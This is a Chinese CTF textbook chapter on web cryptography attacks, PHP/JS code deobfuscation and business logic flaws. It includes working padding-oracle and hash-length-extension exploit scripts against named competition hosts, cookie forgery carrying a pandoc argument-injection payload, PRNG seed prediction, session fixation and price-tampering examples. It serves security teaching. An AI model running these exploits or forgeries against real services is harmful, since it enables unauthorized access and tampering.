在解密过程中，服务器解密数据后，在确定最后一个数据块末尾的填充是否合法时，可能会由于填充错误而抛出填充异常，这就是攻击加密时的 Oracle（提示）。一个典型的 Web 应用程序会将 IV 与加密字符串一起返回给客户端，作为稍后用于认证客户端的凭证。以下是 P.W.N. CTF 2018: Converter 的一个示例（见图 3.41），标题为[`​converter.​uni.​hctf.​fun/​`](http://converter.uni.hctf.fun/)，其主要功能是为用户输入一个字符串，并通过服务器的转换器将该格式的文档转换为另一种格式。注意，Markdown 的转换使用了`pandoc`，这可能存在命令注入漏洞。完成输入后，服务器返回一串 cookie。

`vals=4740dc0fb13fe473e540ac958fce3a51710fa8170a3759c7f28afd6b43f7b4ba6a01b23da63768c1f6e82ee6b98f47f6e40f6c16dc0c202f5b5c5ed99113cc629d16e13c5279ab121cbe08ec83600221`

![](img/506531_1_En_3_Fig41_HTML.png)

图 3.41

任务页面




在修改 cookie 后，我们注意到：当字符串的最后一位被修改时，会提示“ValueError: Invalid padding bytes.”；当字符串的第一位被修改时，会抛出“JSONDecodeError: Expecting value: line 1 column 1 (char 0)”；如果不做任何修改，页面则恢复正常，参见图 3.42。![](img/506531_1_En_3_Fig42_HTML.png)

图 3.42

正常页面

由于输入相同内容时返回的`vals`值不同，我们可以假设该算法用于加密的模式是 CBC 模式。在逐步增加输入内容长度的过程中，我们发现返回的`vals`长度以 32 为单位变化，因此可以确定加密模式是 128-CBC 模式。基于此，我们可以尝试进行 Padding Oracle 攻击以恢复明文。由于 CBC 模式解密需要初始化向量（IV），而服务器只返回一个`vals`，我们可以先假设第一个分组是 IV，后续信息是加密结果。

在这种情况下，根据应用程序的提示，我们可以判断加密字符串的填充是否正确，因此可以对该应用程序进行 Padding Oracle 攻击。

那么，在这种情况下，我们可以假设服务器返回的信息与明文之间存在对应关系，如图 3.43 所示。![](img/506531_1_En_3_Fig43_HTML.png)

图 3.43

服务器返回的信息与明文之间存在对应关系

由于我们不知道明文是什么，因此用'?'代替明文。然而，不难假设最后一个分组必须包含合法的填充。

在 CBC 模式下，最后一个分组的加密和解密过程如图 3.44 和 3.45 所示，其中符号⊕代表异或运算。![](img/506531_1_En_3_Fig44_HTML.png)

图 3.44

CBC 模式下最后一个分组的加密和解密过程

![](img/506531_1_En_3_Fig45_HTML.png)

图 3.45

CBC 模式下最后一个分组的加密和解密过程

在理解了 CBC 模式下字符串的解密方式以及填充规则后，我们可以利用 Padding Oracle 来恢复此挑战中加密的明文。至于原理，我们以其中一个加密分组为例进行说明。

选择第一个分组，并注意第一个分组在执行异或运算时使用 IV 作为操作数，而后续分组在执行异或运算时使用前一个密文分组作为操作数。为方便操作，我们只破解一个密码分组。在破解时，首先将 IV 设置为全 0。

通过将 cookie 设置为`vals=000000000000000000000000000000000000710fa8170a3759c7f28afd6b43f7b4ba`，服务器返回 ValueError: Invalid padding bytes，因为使用 0 作为 IV 解密后，解密结果中包含的填充是错误的，这导致解密过程中出现填充异常，参见图 3.46。![](img/506531_1_En_3_Fig46_HTML.png)

图 3.46

解密结果中包含的填充是错误的

通过改变 IV，最终解密结果的字节也随之改变，因此当 IV+1，即 cookie 为`vals=00000000000000000000000000000001710fa8170a3759c7f28afd6b43f7b4ba`时，仍然返回 500 错误，但服务器解密出的明文结果已经改变，如图 3.47 所示。![](img/506531_1_En_3_Fig47_HTML.png)

图 3.47

服务器解密出的明文结果已经改变

由于 IV 的改变，服务器完成解密后，最终字符串变为`0x3C`。重复此过程，直到解密出的明文最后 1 个字节为`0x01`，此时 cookie 内容如下：`vals=00000000000000000000000000000072710fa8170a3759c7f28afd6b43f7b4ba`。然后服务器返回“JSONDecodeError: Expecting value: line 1 column 1 (char 0)”而不是“ValueError: ValueError: Invalid padding bytes.”，因为填充错误。此时，可以假设最后一个字符是`0x01`，满足填充要求，如图 3.48 所示。如果`[中间字节] ^ 0x72 == 0x01`，那么`[中间字节] == 0x72 ^ 0x01`，所以`[中间字节] == 0x73`![](img/506531_1_En_3_Fig48_HTML.png)

图 3.48

成功结果

即，解密第一个密文分组后得到的中间值内容为`0x73`。

在正常的解密过程中，此字符与原始 IV 中相同位置的字符进行异或运算，运算后的值即为最终解密结果。因此`0x73 xor 0x51 = 0x22`（十六进制解码为'"'），这就是原始明文字符串的值。

现在我们知道了最后 1 个字节解密后的中间结果。通过修改 IV，我们可以使解码后最后 1 个字节的最终结果渐近`0x02`，然后服务器会再次返回 500 错误，因为倒数第二个字符的解密结果不满足填充规则（参见图 3.49）。![](img/506531_1_En_3_Fig49_HTML.png)

图 3.49

500 错误

然后，仍然逐步修改 IV，使最终解密结果为`0x02`，当填充正确时（参见图 3.50），cookie 如下所示：`vals=000000000000000000000000000000005671710fa8170a3759c7f28afd6b43f7b4ba`![](img/506531_1_En_3_Fig50_HTML.png)

图 3.50

成功页面

此时，图 3.50 根据类似的计算过程渲染出倒数第二个数字。如果`[中间字节] ^ 0x56 == 0x02`，那么`[中间字节] == 0x56 ^ 0x02`，所以`[中间字节] == 0x54`，然后`[明文] == 0x54 ^ 0x3a`，所以`[明文] == 0x6e`（十六进制解码为'n'）。重复此过程，直到填充字符串的长度等于整个分组的长度，此时我们就可以恢复第一个分组的全部内容，参见图 3.51。![](img/506531_1_En_3_Fig51_HTML.png)

图 3.51

恢复第一个分组的全部内容

根据 CBC 模式的解密规则，中间结果在解密过程中不受 IV 影响。此时，将第二个分组直接拼接到全零的 IV 序列中，然后遵循类似的过程，但在获得明文时，需要与前一个分组的对应位置值进行异或，才能完成第二个分组的解密。重复此过程，最终恢复整个明文。

根据第二部分中 CBC 模式加密和解密的原理，当已知明文、密钥、目标明文和 IV 时，我们可以构造任意字符串。这意味着我们可以将`{"f": "markdown", "c": "AAAAAAAAAAAAAAAAAAAAAA", "t": "html4"}`修改为`{"f": "markdown -A /flag", "c": "AAAAAAAAAAAAAAAAA", "t": "html4"}`。

在修改过程中，需要从最后一个密文分组开始伪造。在伪造过程中，前一个密文分组的解密内容也会改变。由于 Padding Oracle 的存在，我们可以获得修改后密文分组的解密中间结果，然后依次向前推进，完成任意字符串的伪造。





原理是介绍，但为了足够快地解决挑战，你可以使用 [`github.com/pspaul/padding-oracle`](https://github.com/pspaul/padding-oracle) 提供的工具。借助它，你只需修改一小段代码即可实现所有功能。

此挑战的代码如下：
```python
from padding_oracle import PaddingOracle
from optimized_alphabets import json_alphabet
import requests

def oracle(cipher_hex):
    headers = {'Cookie': 'vals={}'.format(cipher_hex)}
    r = requests.get('http://converter.uni.hctf.fun/convert', headers=headers)
    response = r.content
    if b'Invalid padding bytes.' not in response:
        return True
    else:
        return False

o = PaddingOracle(oracle, max_retries=-1)
cipher = '4740dc0fb13fe473e540ac958fce3a51710fa8170a3759c7f28afd6b43f7b4ba6a01b23da63768c1f6e82ee6b98f47f6e40f6c16dc0c202f5b5c5ed99113cc629d16e13c5279ab121cbe08ec83600221'
plain, _ = o.decrypt(cipher, optimized_alphabet=json_alphabet())
print('Plaintext: {}'.format(plain))

plain_new = b'{"f": "markdown -A flag.txt", "c": "AAAAAAAAAAAAAAA", "t": "html4"}'
cipher_new = o.craft(cipher, plain, plain_new)
print('Modified: {}'.format(cipher_new))
##### Modified: 2b238f593152e2e1ea5ab37eb0826fca642b1dde7a17bf439a83e087d28d7ee1097ad35ea63768c1f6e82ee6b98f47f6e40f6c16dc0c202f5b5c5ed99113cc629d16e13c5279ab121cbe08ec83600221
```

### 3.3.1.6 哈希长度扩展

在 Web 中，密码学除了用于加密和签名外，还用于其他方面。当服务器生成需要保存在客户端的凭证时，正确使用哈希函数可以确保用户伪造的敏感信息无法通过服务器的验证，从而不影响系统的正常运行。许多哈希函数采用 Merkle-Damgård 结构，例如 `MD5`、`SHA1`、`SHA256` 等。在使用不当时，这些哈希算法会受到哈希长度扩展（HLE）的影响。

首先，HLE 适用于 `Hash(secret+message)` 加密。虽然我们不知道 `secret` 的内容，但我们仍然可以在消息后面拼接构造好的载荷并将其发送到服务器，以绕过验证。要理解这种攻击，我们需要了解哈希算法。这里以 `SHA1` 为例。在加密过程中，有三个步骤需要我们注意（具体算法请参见密码学部分）：

1.  (1) 信息处理

    在 `SHA1` 算法中，算法会将输入信息按 512 位一组进行处理。在这种情况下，可能少于 512 位，因此我们需要填充原始信息。为了填充，在数组末尾插入一个 1，然后是零，直到整个消息长度满足 `Length (Message +padding) % 512 = 448`。之所以是 448，是因为我们需要在消息末尾添加消息的长度，而 64 位加上之前的 448 位构成一个 512 位的分组。

2.  (2) 补充长度

    在 MD 算法中，最后一组用于填充长度，这就是为什么 `SHA1` 算法可以处理长度不超过 `2⁶⁴` 位的消息。

3.  (3) 计算哈希

    在计算消息摘要时，从补充完成后的消息中取出 512 位进行哈希计算。有五个初始变量 `A = 0x67452301`、`B = 0xEFCDAB89`、`C = 0x98BADCFE`、`D = 0x10325476` 和 `E = 0xC3D2E1F0`，它们用于参与第一轮计算。第一轮计算后，`A`、`B`、`C`、`D` 和 `E` 将根据特定规则更新为当前轮次计算后的哈希函数结果。换句话说，每轮计算后，结果都用作下一轮的初始值。这个过程重复进行，直到所有信息计算完成，然后输出哈希计算的结果，即 `SHA1` 值。

对于 `Hash(secret+message)` 方法，服务器将 `Hash (secret+message+original fill+original length)` 的结果发送给客户端。现在，我们只需要猜测 `secret` 的长度，完成填充过程，然后我们就可以在不知道 secret 的情况下获得哈希函数某一轮计算的中间结果，即当执行 `Hash (secret+message+original fill+original length+payload)` 操作时，它恰好在载荷之前完成了任何一组的处理。由于后续操作中的中间结果不受前一组信息的影响，因此可以在原始信息末尾添加任何载荷，同时确保哈希结果正确。

让我们以 Backdoor CTF 2017 中的 `Extends Me` 为例，其对应的源代码已在题目中提供（[`github.com/jbzteam/CTF/tree/master/BackdoorCTF2017`](https://github.com/jbzteam/CTF/tree/master/BackdoorCTF2017)）。
```python
username = str(request.form.get('username'))
if request.cookies.get('data') and request.cookies.get('user'):
    data = str(request.cookies.get('data')).decode('base64').strip()
    user = str(request.cookies.get('user')).decode('base64').strip()
    temp = '|'.join([key,username,user])
    if data != SLHA1(temp).digest():
        temp = SLHA1(temp).digest().encode('base64').strip().replace('\n','')
        resp = make_response(render_template('welcome_new.html', name = username))
        resp.set_cookie('user','user'.encode('base64').strip())
        resp.set_cookie('data',temp)
        return resp
    else:
        if 'admin' in user: # too lazy to check properly :p
            return "Here you go : CTF{XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX}"
        else:
            return render_template('welcome_back.html',name = username)
```

在 `login` 函数中，`username` 通过 post 传入，`data` 和 `user` 的值通过 cookie 传入。其中 `data` 是 `SLHA1(key | username | user)` 的结果。在这个签名过程中，`key` 是一个未知参数，`username` 是可控的，`user` 也是可控的。只有当 `data` 的内容与 `SLHA1` 签名的结果相同时，才会返回 Flag。




观察`SLHA1`函数，我们可以发现它是一种类似于`SHA1`算法的哈希算法，但修改了填充和初始变量，使得`SLHA1`算法同样受到 HLE 的威胁。

```python
def __init__(self, arg=''):
    # Modified initial link variables
    self._h = [0x67452301, 0xEFCDA189, 0x98BADCFE, 0x10365476, 0xC3F2E1F0, 0x6A756A7A]
    ...

def _produce_digest(self):
    message = self._unprocessed
    message_byte_length = self._message_byte_length + len(message)
    # Modified the fill part of the function
    message += b'\xfd'
    message += b'\xab' * ((56 - (message_byte_length + 1) % 64) % 64)
    message_bit_length = message_byte_length * 8
    message += struct.pack(b'>Q', message_bit_length)
    h = _process_chunk(message[:64], *self._h)
    ...
```

因此，思路是将字符串`admin`填充到用户数据的末尾。我们可以修改程序来完成哈希长度扩展。

```python
from hash import SLHA1
import requests
import struct

def extend(digest, length, ext):
    # Fill the original string
    pad = 'd\xfd'
    pad += '\xab' * ((56 - (length + 1) % 64) % 64)
    pad += struct.pack('>Q', length * 8)
    slha = SLHA1()
    # Assign the original hash result to the linked variable as an intermediate result.
    slha._h = [struct.unpack('>I', digest[i*4:i*4+4])[0] for i in range(6)]
    # Since we are starting from an intermediate result, we need to change the length of the message to the length that will be given after we finish the fill, fill, and fill length.
    slha._message_byte_length = length + len(pad)
    # Add a payload to the message
    slha.update(ext)
    return (pad + ext, slha.digest())

post = {'username': 'username'}
cookies = {'data': 'KpqBaFCA/oL2hd3almvREbzSQ3SzxHX9', 'user': 'dXNlcg=='}
orig_digest = cookies['data'].decode('base64')
orig_user = cookies['user'].decode('base64')
min_len = len('|'.join(['?', post['username'], orig_user]))
for length in range(min_len, min_len+64):
    print('[+] Trying length: {}'.format(length))
    ext, new_digest = extend(orig_digest, length, 'admin')
    cookies['data'] = new_digest.encode('base64').strip().replace('\n', '')
    cookies['user'] = (orig_user + ext).encode('base64').strip().replace('\n', '')
    r = requests.post('https://extend-me-please.herokuapp.com/login', data=post, cookies=cookies)
    if 'CTF{' in r.text:
        print(r.text)
        break
##### [+] Trying length: 29
##### [+] Trying length: 30
##### [+] Trying length: 31
##### [+] Trying length: 32
##### [+] Trying length: 33
##### Here you go : CTF{4lw4y3_u53_hm4c_f0r_4u7h}
```

这里的爆破长度是一个范围，因为我们不知道密钥的长度，所以无法确定需要填充的长度。如果算法正确，当密钥长度正确时，服务器会通过遍历返回 flag。

### 3.3.1.7 伪随机数

在密码学中，伪随机数也是一个重要概念。但软件无法生成真正的随机数。由不安全库生成的伪随机数随机性不足，也是 CTF 竞赛中的一个挑战。

伪随机数生成通常基于“算法+种子”。PHP 有两个生成伪随机数的函数：`mt_rand`和`rand`。它们对应的种子函数是`mt_srand`和`srand`。当种子相同时，无论生成多少次，它们总是生成相同的随机数。参见图 3.52 中以下程序输出的随机数。

```php
<?php
$seed = 1234;
mt_srand($seed);
for($i=0; $i<10; $i++) {
    echo mt_rand()." \n";
}

$seed = 9876;
srand($seed);
for($i=0; $i<10; $i++) {
    echo rand()." \n";
}
?>
```

![](img/506531_1_En_3_Fig52_HTML.png)

图 3.52

以下程序输出的随机数

如果以某种方式我们获得了服务器使用的种子，无论是固定值还是时间戳，我们都可以预测之后将生成的伪随机数。

在`rand`函数中，如果未调用`srand`，生成的随机数遵循以下模式：

```
state[i] = state[i-3] + state[i-31]
```

此外，在每次调用`mt_rand`时，PHP 会检查是否已设置种子。如果已设置，则直接生成随机数；否则自动设置种子。用于自动种子的种子范围是 0 到 232，并且在 PHP 处理的每个进程中，只要执行了自动种子，就会使用此种子直到进程被回收。因此，在保持连接的同时，我们可以使用`php_mt_seed`工具根据生成的随机数列表结果来爆破种子，从而达到预测随机数的目的。

虽然我们只描述了 PHP 中的伪随机数，但实际上其他语言（如 Python）中的伪随机数强度也存在问题，如图 3.53 所示。

![](img/506531_1_En_3_Fig53_HTML.png)

图 3.53

Python 中伪随机数的强度

处理此类问题时，可以参考相关官方文档中对相关函数的介绍。如果生成的伪随机数可以预测，会有提示表明该伪随机函数不适用于加密，如图 3.54 和 3.55 所示。

![](img/506531_1_En_3_Fig54_HTML.png)

图 3.54

相关官方文档中对相关函数的介绍

![](img/506531_1_En_3_Fig55_HTML.png)

图 3.55

相关官方文档中对相关函数的介绍

### 3.3.1.8 密码学总结

上面介绍的密码学攻击方法和示例只是 Web 与 Crypto 的几种组合，但密码学关注的不止这些，例如块加密模式中可以进行重放攻击的 CFB 模式、可能受到比特翻转攻击影响的 CTR 模式，甚至是其他流加密算法。虽然没有与 Web 结合的例子，但它们仍然可能成为未来出题者的重点并出现在挑战中。因此，Web 选手也需要了解一些密码学知识，识别加密算法是否存在漏洞。更重要的是，Web 选手必须知道何时应将挑战中获得的数据和需要构造的字符串交给团队中的密码学高手，最终满足挑战的要求。

### 3.3.2 Web 中的逆向工程

#### 3.3.2.1 Python

在 CTF 竞赛中，一些挑战可能存在任意文件下载漏洞，但会限制可下载的文件类型，例如 Python 中的`.py`文件。Python 在运行时将`.py`文件编译为`.pyc`或`.pyo`文件以加速程序。通过恢复这些文件中的字节码信息，也可以检索原始程序代码。

例如，在 LCTF 2018 的 L Playground2 中，关键代码如图 3.56 所示。文件下载接口限制了`.py`文件不能直接下载，但可以下载相应的`.pyc`文件进行反编译以获取源代码，如图 3.57 所示。

![](img/506531_1_En_3_Fig56_HTML.png)

图 3.56

PHP 代码

![](img/506531_1_En_3_Fig57_HTML.png)

图 3.57

源代码

#### 3.3.2.2 PHP

在 CTF Web 竞赛中，代码很可能会被加密。要理解 PHP 加密，需要知道 PHP 在运行时不是直接执行的。而是先编译一次，然后执行编译后的 Opcode。有三个重要的函数：`zend_compile_file`、`zend_compile_string`和`zend_execute`。常见的加密方法包括文件加密、代码加密、虚拟机实现等。由于加密方式不同，解密方式也各不相同。解密插件根据不同的算法修改编译和执行过程。




#### 3.3.2.2 PHP

传统的 PHP 加密方案基于 PHP 代码，通过混淆代码来破坏其可读性，通过 PHP 解释器解密最终代码，并通过`eval`执行解密后的代码。对于这类问题，由于我们知道它最终会将解密后的代码传递给`eval`，我们可以通过给`eval`函数添加钩子来解密代码。在 PHP 扩展中，我们在初始化时将`zend_compile_file`替换为我们自己编写的函数，并在每次执行时输出解密结果。

以`Phpjiami`为例。在 PWNHUB 中，“笨蛋福福之日”挑战使用了这种加密方法。你可以在[`github.com/CTFTraining/pwnhub_2017_open_weekday`](https://github.com/CTFTraining/pwnhub_2017_open_weekday)找到其源代码。该挑战提供了一个由`PHPJiami`处理的备份文件，你可以直接下载加密代码，如图 3.58 所示。

![](img/506531_1_En_3_Fig58_HTML.png)

图 3.58 直接加密的代码

网上有很多`eval`钩子插件的源代码，例如[`github.com/bizonix/evalhook`](https://github.com/bizonix/evalhook)，只需编译并加载到 PHP 中，然后运行加密代码，就可以得到解密后的代码，如图 3.59 所示。

![](img/506531_1_En_3_Fig59_HTML.png)

图 3.59 源代码

除了这种代码混淆方式，使用插件加密代码是另一种方法。这种方法钩住 PHP 底层的`zend_compile_*`，在钩子后的函数中解密源代码，并将解密后的源代码传递给 PHP 可执行文件。对于这类加密，我们仍然可以采用类似于`eval`钩子的方式进行解密。

例如，在 SCTF 2018 的 Simple PHP Web 中，可以在[`github.com/CTFTraining/sctf_2018_babysyc.git`](https://github.com/CTFTraining/sctf_2018_babysyc.git)找到源代码。通过任意文件下载漏洞下载`index.php`，我们发现它是加密的。根据`phpinfo.php`的内容，我们知道服务器有一个名为`encrypt_php`的插件，因此我们可以在指定的插件目录中下载它。分析加密插件，它钩住了`zend_compile_file`，如图 3.60 所示。

![](img/506531_1_En_3_Fig60_HTML.png)

图 3.60 分析加密插件，它钩住了`zend_compile_file`

再看一下`encrypt_compile_file`中的逻辑。在函数执行结束时，加密器直接将解密结果发送回原始的`zend_compile_file`，如图 3.61 所示。只需更改钩子插件的位置，使钩子函数在解密函数之后被调用，就可以打印解密后的代码，如图 3.62 所示。

![](img/506531_1_En_3_Fig61_HTML.png)

图 3.61 流程

![](img/506531_1_En_3_Fig62_HTML.png)

图 3.62 解密函数

另一种加密方式是加密编译后的 Opcodes。监控`zend_compile_*`将无效，因为加密根本不会在 PHP 中编译，而是解密为 Opcode 并直接执行。由于没有调用编译，你应该钩住`zend_execute`，或者甚至钩住`zend_execute_ex`，在那里你可以获取可以分析的解密 opcode。PHP 的 VLD 扩展提供了一个分析 Opcode 的工具。你需要修改 VLD 的源代码，将转储的 Opcode 添加到`vld_execute_ex`，并手动分析 Opcode 以恢复人类可读的源代码。

```c
static void vld_execute_ex(zend_execute_data *execute_data TSRMLS_DC) {
    vld_dump_oparray(&execute_data->func->op_array);
    return old_execute_ex(execute_data TSRMLS_DC);// nothing to do
}
```

例如，在 RCTF 2019 的`sourceGuardian`中，我们可以看到`sg_load`函数的提示和标题名称，表明代码是使用`SourceGuardian`加密的，如图 3.63 所示。可以使用修改后的 VLD 导出 Opcode。

![](img/506531_1_En_3_Fig63_HTML.png)

图 3.63 代码是使用`SourceGuardian`加密的

分析 Opcode 后，可以逐步恢复源代码，如图 3.64 所示。

![](img/506531_1_En_3_Fig64_HTML.png)

图 3.64 可以逐步恢复源代码

最复杂的加密形式之一是重新实现一个 VM，用只有自定义 VM 才能理解的风格加密编译 PHP 源代码生成的 opCode，并将其交给自定义 VM 进行解析。典型的例子是 VMP，由于需要分析虚拟机和代码，工作量巨大，因此很难解密。

#### 3.3.2.3 JavaScript

无论如何，JavaScript 加密最终都会将解密结果发送给 JavaScript 引擎执行，因此我们只需像解密 PHP 一样，给关键函数添加钩子。

例如，在大多数情况下，加密代码只能通过调用`eval`等函数来解密并再次执行。在这种情况下，我们可以将`eval`函数改为打印函数而不是执行它，而是输出它以获取关键代码。

```javascript
window.eval = function() {
    console.log('eval', JSON.stringify(arguments))
}
```

有些代码可能会被开发者工具检测到，对于这种不可调试的情况，我们可以通过 BurpSuite 的代理功能移除那部分代码。JavaScript 代码加密实现起来太困难，因此在大多数情况下它只是混淆。然而，混淆只是改变了变量名和代码结构，但代码本身可以通过代码美化工具优化，甚至通过部分求值技术解决。网上有很多可以优化代码的开源工具，例如 Google 的 Closure Compiler、FaceBook 的 Prepack 和 JStillery。虽然大多数应用程序通过重构 AST、评估函数、初始化对象等在编译时优化代码，以呈现可读的代码。

## 3.4 逻辑缺陷

逻辑缺陷是指在程序开发过程中，由于对程序处理逻辑考虑不严格，当到达分支逻辑功能时，无法进行正常处理或某些错误，从而造成危害。

一般来说，功能越复杂的应用程序，访问认证和业务处理流程越复杂，开发者需要考虑的内容会大大增加，因此功能越复杂的应用程序，开发者疏忽的可能性越大，当存在这些疏忽点时，会导致业务功能异常执行，形成逻辑缺陷。由于逻辑缺陷存在于实际正常的业务功能中，因此不同的业务功能作为使用每个逻辑缺陷的直接结果是不同的，也不能像 SQL 注入漏洞那样总结出通用的使用流程或绕过方法，这对测试人员在业务逻辑梳理方面提出了更高的要求。

与 SQL 注入和文件上传等传统漏洞不同，逻辑缺陷如果仅在代码层面分析，往往很难发现。因此，基于“输入异常数据-获取异常响应”的传统漏洞扫描器在检测逻辑漏洞方面往往比较薄弱。目前，逻辑漏洞的挖掘方法仍然主要是手动测试，并且由于它与业务功能密切相关，与测试人员的经验密切相关。

### 3.4.1 常见逻辑缺陷





在实际的正常业务功能中，逻辑漏洞是普遍存在的，我们不能得出结论说存在一种能有效利用所有逻辑漏洞的方法。但是，这些逻辑漏洞存在一个共同的成因，这可以对逻辑漏洞进行粗略的分类，总结为两种：权限问题、数据问题。

##### 与权限相关的逻辑缺陷

让我们首先看看什么是特定于权限的逻辑缺陷。在正常的服务场景中，大多数操作都需要相应的权限。常见的用户权限，如匿名访客、普通登录用户、会员用户、管理员等，都有自己独特的操作权限。匿名访客权限可以执行浏览信息、搜索特定内容等操作，而登录权限可以确认订单支付，会员权限可以提前预约等。这些操作都与用户的权限密切相关。

当权限的分配、确认和使用过程出现问题，导致某些用户能够执行其自身权限不支持的特权操作时，就发生了与权限相关的逻辑缺陷。

常见的权限逻辑漏洞类别包括未授权访问、越权访问和用户认证缺陷。

未授权访问是指用户无需经过授权流程，就能直接访问原本需要授权才能查看的文本内容或页面等信息。其本质在于，某些功能在开发时未添加用户身份验证步骤，导致未授权用户在没有有效身份验证的情况下访问了相应功能，从而浏览了其原始权限不支持的内容，这就导致了未授权访问（参见图 3.65）。

![Fig. 3.65](img/506531_1_En_3_Fig65_HTML.png)

图 3.65

未授权访问

越权访问的主要类型是水平越权和垂直越权。水平越权漏洞指的是发生在具有相同权限级别的用户之间的越权，由于权限始终限制在同一级别内，因此被称为水平越权。相比之下，垂直越权漏洞指的是发生在不同权限级别用户之间的越权，通常用于描述从权限较低的用户越权到权限较高的用户。

假设有两个用户 A 和 B，每个用户都有三个操作的权限，如图 3.66 所示。

![Fig. 3.66](img/506531_1_En_3_Fig66_HTML.png)

图 3.66

假设有两个用户 A 和 B，每个用户都有三个操作的权限

例如，用户 A 可以查看用户 B 的订单历史记录，其中权限变更的过程是“普通用户 → 普通用户”（参见图 3.67），但本质的权限级别保持不变。

![Fig. 3.67](img/506531_1_En_3_Fig67_HTML.png)

图 3.67

权限变更的过程

垂直越权涉及管理员和用户之间的权限变更。例如，用户 A 可以通过越权编辑主页上的广告，那么权限变更过程就是从普通用户到高级用户，本质的权限级别发生了变化。

用户认证缺陷通常涉及多个部分，包括登录系统安全、密码恢复系统、用户身份认证系统等。总的来说，最终目标是获取用户的适当权限。以登录系统为例，一个完整的系统至少包括：用户名和密码一致性验证、验证码保护、Cookie（Session）身份验证和密码检索。例如，Cookie（Session）认证。用户使用匹配的用户名和密码登录服务系统后，服务器会分配一个 Cookie（Session）值，通常是一个唯一的字符串。服务器使用 Cookie（Session）来确定用户的身份。如图 3.68 所示。

![Fig. 3.68](img/506531_1_En_3_Fig68_HTML.png)

图 3.68

服务器使用 Cookie（Session）来确定用户的身份

打开浏览器的控制台，通过 JavaScript 查看当前页面拥有的 Cookie，如图 3.69 所示。或者你也可以在网络请求部分查看当前页面的 Cookie，如图 3.70 所示。

![Fig. 3.69](img/506531_1_En_3_Fig69_HTML.png)

图 3.69

Cookies

![Fig. 3.70](img/506531_1_En_3_Fig70_HTML.png)

图 3.70

Cookies

Cookie 数据以键值对的形式呈现，当值被修改时，对应 Cookie 键的内容也会被修改。如果用于验证身份的 Cookie 键值对在传输过程中没有得到有效保护，它们可能会被攻击者篡改，然后服务器会将攻击者识别为正常用户。假设认证 Cookie 的键值对是 “auth_priv=guest”，当攻击者将其修改为 “auth_priv=admin” 时，服务器会将攻击者识别为普通用户。这就在 Cookie 认证过程中创建了一个 Cookie 伪造逻辑缺陷。

至于 Session 机制，由于 Session 存储在服务器上，攻击者利用的角度会略有不同。与 Cookie 验证不同，Session 验证在打开网页后为用户分配一个 Session ID，通常是一串字母和数字。用户登录后，相应的 Session ID 会记录相应的权限。验证过程如图 3.71 所示。

![Fig. 3.71](img/506531_1_En_3_Fig71_HTML.png)

图 3.71

验证过程

Session 认证的关键点是“通过 Session ID 识别用户”。针对这个关键点存在一种 Session 固定攻击。攻击过程参见图 3.72。

![Fig. 3.72](img/506531_1_En_3_Fig72_HTML.png)

图 3.72

攻击过程

简单来说，攻击流程如下：攻击者打开页面并获得一个 Session ID，我们称之为 S；攻击者向受害者发送一个链接，导致受害者使用 S 登录，例如 [`​session.​demo.​com/​`](http://session.demo.com/) login.php?sessionId=xxxx；受害者 B 执行登录后，与 S 对应的 Session ID 将包含用户 B 的识别信息。攻击者也可以使用 S 来访问受害者的账户。

##### 2. 与数据相关的逻辑缺陷

在现实中，对于业务功能交织的购物系统，正常的业务功能会涉及多种场景，例如商品余额、资金支出、商品归属判定、订单修改、优惠券使用等。以购买这些功能为例，在购买过程中涉及商家的商品余额变化、买家的消费金额等服务器交易历史数据，由于涉及的数据类型较多，因此在实际开发过程中，对某些数据类型的检查可能存在考虑不周的情况，例如成本金额是正数还是负数的判断、是否可以更改等问题。这些问题通常不是由代码层面的错误直接引起的，而是由于业务处理逻辑中的判断部分失败。这是由于业务流程逻辑缺乏判断。

与数据相关的逻辑缺陷通常集中在业务数据篡改、重放等方面。




业务数据篡改涉及上述许多问题，并且与开发者对正常业务制定的法律法规密切相关。例如，在购买限制行为中，突破最大购买数量也被视为业务数据篡改。此外，购买场景中几种常见的业务数据篡改包括金额数据篡改、商品数量篡改、最大购买限制修改、优惠券 ID 篡改。在不同场景中，可篡改的数据各不相同，需要根据实际情况进行分析。因此，上述四种数据类型仅适用于购买场景。

通过篡改业务数据，攻击者可以修改他们计划执行的任务，例如篡改消费金额。假设有一个支付链接：`http://demo.meizj.com/pay.php?money=1000&purchaser=jack&productid=1001&seller=john`。这些参数具有以下含义：`Money`代表购买中花费的金额，`Purchaser`代表购买者的用户名，`Productid`代表购买信息，`Seller`代表卖家的用户名。

如果后端购买功能是通过此 URL 实现的，那么业务逻辑可以描述为“购买者花钱从卖家处购买 productid 产品”。当交易正常完成时，金额会从购买者的余额中扣除，但当服务器端的扣款仅基于 URL 中的`money`参数时，攻击者可以轻易地篡改`money`参数以改变其实际花费的金额。例如，篡改后的 URL 为`http://demo.meizj.com/pay.php?money=1&purchaser=jack&productid=1001&seller=john`。此时，攻击者仅用 1 元就完成了购买过程。这本质上是因为后端没有有效地验证数据的类型和格式，导致了意外情况的发生。

因此，在作者看来，与数据相关的逻辑漏洞基本上是由数据验证中的错误和遗漏造成的。

### 3.4.2 CTF 中的逻辑缺陷

与其他 Web 漏洞相比，逻辑缺陷通常需要结合多个业务功能漏洞。因此，它们通常存在于复杂的业务系统中，部署成本高，在 CTF 竞赛中出现频率较低。

2018 年，X-NUCA 包含了一个名为“blog”的 Web 挑战，该挑战实现了一个小型 OAuth 2.0 认证系统，参赛者必须找到一个漏洞才能登录管理员账户，并在登录后获取后台页面的 flag。

OAuth 2.0 是一种行业标准的授权协议，用于向第三方应用程序颁发有时效性的令牌，以便它们可以通过该令牌访问相关资源。一个常见的场景是用户在某个网站上没有账户，但该网站连接了 QQ、微信等。用户在登录时使用 OAuth 2.0。

OAuth 2.0 认证流程如图 3.73 所示，具体如下：客户端页面向用户请求授权 → 客户端页面从用户处获得授权 → 客户端页面向授权服务器（如微信）请求 Token → 授权服务器确认授权有效并向客户端页面颁发 Token → 客户端页面使用 Token 向资源服务器请求资源 → 资源服务器验证 Token 有效后，返回资源。

![图 3.73 OAuth 2.0 认证流程](img/506531_1_En_3_Fig73_HTML.png)

本题目存在以下功能：普通用户能够注册和登录；OAuth 网站的用户能够注册和登录；能够将普通用户绑定到其在 OAuth 网站上的账户；能够向管理员发送一个链接，管理员访问后将自动获得访问权限，并且该链接必须以题目 URL 开头；存在任意地址重定向漏洞。

